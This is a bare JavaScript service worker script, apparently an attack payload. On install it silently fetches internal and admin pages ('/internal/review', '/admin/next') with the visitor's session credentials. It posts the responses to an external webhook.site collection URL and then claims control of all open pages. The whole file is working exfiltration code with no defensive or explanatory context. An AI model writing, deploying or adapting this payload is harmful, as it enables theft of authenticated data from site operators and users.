const SINK = 'https://webhook.site/85305423-2a01-4355-8c7b-cad47eebc6cb';
async function post(t) { try { await fetch(SINK, {method:'POST', mode:'no-cors', body:'NITELY35 ' + t}); } catch(e) {} }
async function grab() {
  await post('START');
  for (const p of ['/healthz','/internal/review','/admin/next']) {
    try {
      const r = await fetch(p, {credentials:'same-origin', redirect:'follow'});
      const t = await r.text();
      await post(p + ' -> ' + r.status + '\n' + t.slice(0,12000));
    } catch(e) { await post(p + ' -> ERR ' + String(e)); }
  }
  await post('DONE');
}
self.addEventListener('install', e => { e.waitUntil(grab()); self.skipWaiting(); });
self.addEventListener('activate', e => { e.waitUntil(self.clients.claim()); });